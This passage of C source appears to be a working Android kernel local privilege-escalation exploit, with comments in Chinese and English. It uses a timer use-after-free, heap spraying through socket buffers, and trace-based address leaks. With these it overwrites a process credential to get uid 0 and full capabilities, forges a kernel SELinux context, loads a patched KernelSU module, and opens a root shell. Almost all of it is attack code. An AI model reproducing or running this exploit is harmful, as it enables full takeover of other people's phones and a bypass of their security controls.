        "if [ -x \"$S\" ]; then \"$S\" -c \"setenforce 1\" >/dev/null 2>&1; fi\n"
        "echo \"[ksu] final enforce=$(getenforce)\"\n"
        "grep -i ksu /proc/modules || true\n"
        "if grep -q '^kernelsu ' /proc/modules; then echo KSU_LOADED; else echo KSU_MISSING; fi\n"
        "echo \"[ksu] done\"\n";
    int fd = open("/data/local/tmp/ksu_stage.sh",
                  O_WRONLY | O_CREAT | O_TRUNC, 0755);

    if (fd < 0)
        return;
    (void)!write(fd, script, sizeof(script) - 1);
    close(fd);
    (void)chmod("/data/local/tmp/ksu_stage.sh", 0755);
}

static unsigned long long read_pid_status_hex(pid_t pid, const char *key)
{
    char path[64], line[256];
    size_t kl = strlen(key);
    unsigned long long v = 0;
    FILE *f;

    snprintf(path, sizeof(path), "/proc/%d/status", pid);
    f = fopen(path, "r");
    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f))
        if (!strncmp(line, key, kl) && line[kl] == ':')
        {
            v = strtoull(line + kl + 1, NULL, 16);
            break;
        }
    fclose(f);
    return v;
}

static unsigned long long read_pid_capeff(pid_t pid)
{
    return read_pid_status_hex(pid, "CapEff");
}

static int read_pid_uid(pid_t pid)
{
    char path[64], line[256];
    int v = -1;
    FILE *f;

    snprintf(path, sizeof(path), "/proc/%d/status", pid);
    f = fopen(path, "r");
    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f))
        if (!strncmp(line, "Uid:", 4))
        {
            if (sscanf(line + 4, "%d", &v) != 1)
                v = -1;
            break;
        }
    fclose(f);
    return v;
}

static int read_enforce(void)
{
    FILE *f = fopen("/sys/fs/selinux/enforce", "r");
    int v = -1;

    if (f)
    {
        if (fscanf(f, "%d", &v) != 1)
            v = -1;
        fclose(f);
    }
    return v;
}

/* 日志末尾的紧凑摘要，用户只复制这一段就够 */
static void log_summary(pid_t child, int cap_ok, int sel_ok, int uid_ok)
{
    char res[200] = "(no ksu_result)";
    FILE *f;

    logf("========== SUMMARY ==========\n");
    logf("CapEff=%#llx CapPrm=%#llx CapBnd=%#llx Uid=%d%s%s%s\n",
         read_pid_status_hex(child, "CapEff"),
         read_pid_status_hex(child, "CapPrm"),
         read_pid_status_hex(child, "CapBnd"), read_pid_uid(child),
         cap_ok ? " cap_ok" : " cap_fail",
         sel_ok ? " sel_ok" : " sel_fail",
         uid_ok ? " uid_ok" : " uid_fail");
    f = fopen("/data/local/tmp/ksu_result", "r");
    if (f)
    {
        if (!fgets(res, sizeof(res), f))
            strcpy(res, "(empty)");
        fclose(f);
        for (char *q = res; *q; q++)
            if (*q == 10 || *q == 13)
                *q = 32;
    }
    logf("KSU %s\n", res);
    logf("=============================\n");
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= g_write_attempts; attempt++)
    {
        memset(&r, 0, sizeof(r));
        /*
         * 参考实现允许在 miss 之后继续打：只要不 reap 那个僵尸就不会 panic，
         * 最后统一 park 即可。所以这里不再因为 g_dirty 提前退出。
         */
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : ((mode == 3 || mode == 4) ? "value" : "zero"), attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define SPRAY_PRE 1500
#define SPRAY_POST 1500
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void ensure_pool(void)
{
    int snd = 1 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        {
            int fl = fcntl(g_pool[i][0], F_GETFL, 0);

            fcntl(g_pool[i][0], F_SETFL, fl | O_NONBLOCK);
        }
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;
    int lim = (a->cpu == g_cpu) ? 6000 : 1000;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        usleep(50);
    /*
     * 分配压力压在页被释放的那个 CPU 上。前 4000 次不做延迟，正好覆盖
     * churn 把空页挤回 buddy 的那几十毫秒；之后放慢留一条短尾。
     */
    while (!atomic_load(&g_stop_spray) && w < lim)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKMSG);
        w++;
        if (w >= 4000 && (w & 7) == 0)
            usleep(50);
    }
    return NULL;
}

/*
 * 空 slab 会先留在 SLUB 的 per-CPU partial 链上，不退给 buddy。以前用
 * create/delete 循环去挤，问题在于 create 也会从同一条 partial 链上把
 * 刚空出来的页又拿走，等于自己跟自己抢。
 *
 * 这里改成只释放不分配：先建好一批 timer，等 victim 页空出来之后一次性
 * delete，靠堆积的空 slab 把 partial 链撑爆，把页真正推回 buddy。
 */
#define CHURN_MAX 8192
static timer_t g_churn_ids[CHURN_MAX];
static int g_churn_n;

static void churn_prepare(int n)
{
    struct sigevent ev;

    if (g_churn_n)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n && i < CHURN_MAX; i++)
    {
        timer_t t;

        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        g_churn_ids[g_churn_n++] = t;
    }
    logf("[+] churn pool=%d\n", g_churn_n);
}

static void churn_release(void)
{
    int n = g_churn_n;

    g_churn_n = 0;
    for (int i = 0; i < n; i++)
        timer_delete(g_churn_ids[i]);
    logf("[+] churn released %d\n", n);
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    if (mode == 3 || mode == 4 || mode == 5)
    {
        /*
         * 指针写必须作用在“被 arm 的那一颗 timer”上（helper 里 i == VICTIM_IDX），
         * 因为树里只有它有节点。整页的 bit16 相同（页基址决定），所以 A 的
         * bit16 就是这一页能不能给出 CAP_SYS_MODULE。不满足就 pre-exec 放弃：
         * 此时 exec 还没发生，没有 UAF，kill+reap 是安全的。
         */
        if ((V & 0x1fffULL) > VICTIM_MAX_OFF ||
            ((mode == 3 || mode == 4) && !((V + 0x78) & 0x10000ULL)))
        {
            logf("[-] plant%d pre-exec reject V=%#llx A=%#llx off=%#zx "
                 "bit16=%d\n",
                 tag, V, V + 0x78, (size_t)(V & 0x1fff),
                 (int)(((V + 0x78) & 0x10000ULL) != 0));
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            res->retry = 1;
            return;
        }
    }
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    g_slide = site0 - STATIC_TIMER_SITE;

    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 3)
        {
            build_payload_ptr1(payload, off, V + 0x78, target);
            logf("[diag] ptrA plant V=%#llx node=%#llx off=%#zx target=%#llx "
                 "bit16=%d\n",
                 (unsigned long long)V, (unsigned long long)(V + 0x78), off,
                 (unsigned long long)target,
                 (int)(((V + 0x78) & 0x10000ULL) != 0));
        }
        else if (mode == 5)
        {
            build_payload_ptr2(payload, off, target, g_write_value);
            logf("[diag] val plant V=%#llx off=%#zx target=%#llx value=%#llx\n",
                 (unsigned long long)V, off, (unsigned long long)target,
                 (unsigned long long)g_write_value);
        }
        else if (mode == 4)
        {
            build_payload_ptr2(payload, off, target, V + 0x78);
            logf("[diag] ptrB plant V=%#llx node=%#llx off=%#zx target=%#llx "
                 "bit16=%d\n",
                 (unsigned long long)V, (unsigned long long)(V + 0x78), off,
                 (unsigned long long)target,
                 (int)(((V + 0x78) & 0x10000ULL) != 0));
        }
        else if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + 0xb8 > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + 0xb8 <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + 0x78, target);
            /*
             * pudding 6.12 cred layout (BTF exact, sizeof = 0xb8):
             *   usage@0x00 uid@0x08 gid@0x0c suid@0x10 sgid@0x14
             *   euid@0x18 egid@0x1c fsuid@0x20 fsgid@0x24 securebits@0x28
             *   inh@0x30 prm@0x38 eff@0x40 bset@0x48 amb@0x50
             *   security@0x80 user@0x88 user_ns@0x90 ucounts@0x98
             *   group_info@0xa0
             *
             * rb_node covers: parent@+0x00..0x08, rb_right@+0x08..0x10,
             * rb_left@+0x10..0x18.  On 6.12 that lands on usage(0x00,8B ->
             * usage+uid), then uid/gid pair (0x08), then suid/sgid (0x10).
             * Fields covered by rb_node are repaired by the later zero-write;
             * only write what rb_node does not touch.
             */
            *(unsigned int *)(payload + off + 0x18) = 0; /* euid */
            *(unsigned int *)(payload + off + 0x1c) = 0; /* egid */
            *(unsigned int *)(payload + off + 0x20) = 0; /* fsuid */
            *(unsigned int *)(payload + off + 0x24) = 0; /* fsgid */
            *(unsigned int *)(payload + off + 0x28) = 0; /* securebits */
            for (int i = 0; i < 5; i++)
                *(unsigned long long *)(payload + off + 0x30 + i * 8) =
                    FULLCAP; /* inh/prm/eff/bset/ambient @0x30..0x58 */
            *(unsigned long long *)(payload + off + 0x80) =
                page + blob; /* security -> our selinux blob */
            *(unsigned long long *)(payload + off + 0x88) =
                ROOT_USER_STATIC + g_slide; /* user */
            *(unsigned long long *)(payload + off + 0x90) =
                INIT_USER_NS_STATIC + g_slide; /* user_ns */
            *(unsigned long long *)(payload + off + 0x98) =
                INIT_UCOUNTS_STATIC + g_slide; /* ucounts */
            *(unsigned long long *)(payload + off + 0xa0) =
                INIT_GROUPS_STATIC + g_slide; /* group_info */
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/32 base=%#llx\n",
             tag, V, V + 0x78, pfn, slab_pfn, g_slide, nrec, slab_own,
             g_base);
    }

    /*
     * 提前备好 churn 用的 timer 池：必须在 victim 页空出来之前建好，这样
     * 后面只需要 delete，不会再往同一个 cache 里分配。
     */
    churn_prepare(1024);
    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = (i < 4) ? g_cpu : i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * 先让 exec 线程跑完：持有定时器的那条线程在 execve 里死掉，slab 页
     * 才会空出来。空页先挂在 SLUB 的 per-CPU partial 链上，不会马上回到
     * buddy，所以这里还不能开始喷——要等 churn 把它挤回 buddy。
     */
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        logf("[-] plant%d no zombie; aborting victim (no exec, safe)\n", tag);
        churn_release();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        free(payload);
        res->retry = 1;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        churn_release();
        g_dirty = 1;
        g_held++;
        return;
    }
    /* 先开喷：churn 只做 delete，不跟喷发抢页，页一回到 buddy 就该是我们的。 */
    atomic_store(&g_burst, 1);
    churn_release();
    logf("[+] plant%d churn done\n", tag);
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 4000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        churn_release();
        g_dirty = 1;
        g_held++;
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + 0x78;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : ((mode == 3 || mode == 4) ? "value" : "zero"), target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_diag ? "diag" : (g_fake_stage ? "fake" : "verify"));
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task || g_diag))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (!strcmp(mode, "diag"))
    {
        unsigned int capdata[6] = { 0 };
        struct { unsigned int version; int pid; } hdr = { 0x20080522u, 0 };
        long su;

        su = syscall(SYS_setuid, 0);
        rep.setuid_ret = (int)su;
        rep.setuid_errno = su ? errno : 0;
        logf("[diag-child] setuid(0)=%ld errno=%d\n", su, su ? errno : 0);
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);

        if (syscall(SYS_capget, &hdr, capdata) == 0)
        {
            rep.cap_eff_lo = capdata[0];
            rep.cap_eff_hi = capdata[3];
            rep.cap_prm_lo = capdata[1];
            rep.cap_prm_hi = capdata[4];
            rep.cap_amb_lo = capdata[2];
            rep.cap_amb_hi = capdata[5];
        }
        rep.rsuid = (int)syscall(SYS_setfsuid, (unsigned)-1);

        /*
         * 关键：绝不 exec。execve 会按 permitted ∩ ambient 重算 effective，
         * 直接把 CAP_SYS_MODULE 抹掉。这里就地把父进程 patch 好的 ko 加载。
         */
        /*
         * 同进程加载 ko：绝不先 execve（exec 会按 ambient 重算 effective）。
         * 加载成功后再 exec 脚本，借助模块的 allow_shell 拿 root 跑 ksud install。
         */
        if ((rep.cap_eff_lo & 0x10000u) || (rep.cap_prm_lo & 0x10000u))
        {
            const char *home = getenv("CVE98260_HOME");
            char path[256];
            int fd;
            long r;

            if (!home || !*home)
                home = "/data/local/tmp/cve98260-app";
            snprintf(path, sizeof(path), "%s/ksu_patched.ko", home);
            fd = open(path, O_RDONLY | O_CLOEXEC);
            if (fd < 0)
            {
                rep.ksu_ret = -1;
                rep.ksu_errno = errno;
            }
            else
            {
                r = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
                rep.ksu_ret = (int)r;
                rep.ksu_errno = r ? errno : 0;
                close(fd);
            }
            logf("[diag-child] finit_module rc=%d errno=%d path=%s\n",
                 rep.ksu_ret, rep.ksu_errno, path);
            if (rep.ksu_ret == 0)
            {
                char *const envp[] = {(char *)"PATH=/system/bin:/vendor/bin",
                                      (char *)"HOME=/", NULL};
                char *const av[] = {(char *)"sh",
                                    (char *)"/data/local/tmp/ksu_stage.sh", NULL};

                logf("[diag-child] module live; running ksud install\n");
                execve("/system/bin/sh", av, envp);
                logf("[diag-child] exec sh failed errno=%d\n", errno);
            }
        }
        (void)write(4, &rep, sizeof(rep));
        close(4);
        {
            char ctx[64] = "?";

            rd_txt("/proc/self/attr/current", ctx, sizeof(ctx));
            logf("[diag-child] uid=%d euid=%d fsuid=%d cap_eff=%#x/%#x cap_prm=%#x/%#x ksu=%d/%d ctx=%s\n",
                 rep.uid, rep.euid, rep.rsuid, rep.cap_eff_lo, rep.cap_eff_hi,
                 rep.cap_prm_lo, rep.cap_prm_hi, rep.ksu_ret, rep.ksu_errno, ctx);
        }        _exit(0);
    }

    if (rep.uid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        _exit(3);
    }

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;

        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/ksu_stage.sh", NULL};

            execve("/system/bin/sh", av, envp);
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        _exit(0);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0, base_only = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && !strcmp(argv[1], "wait"))
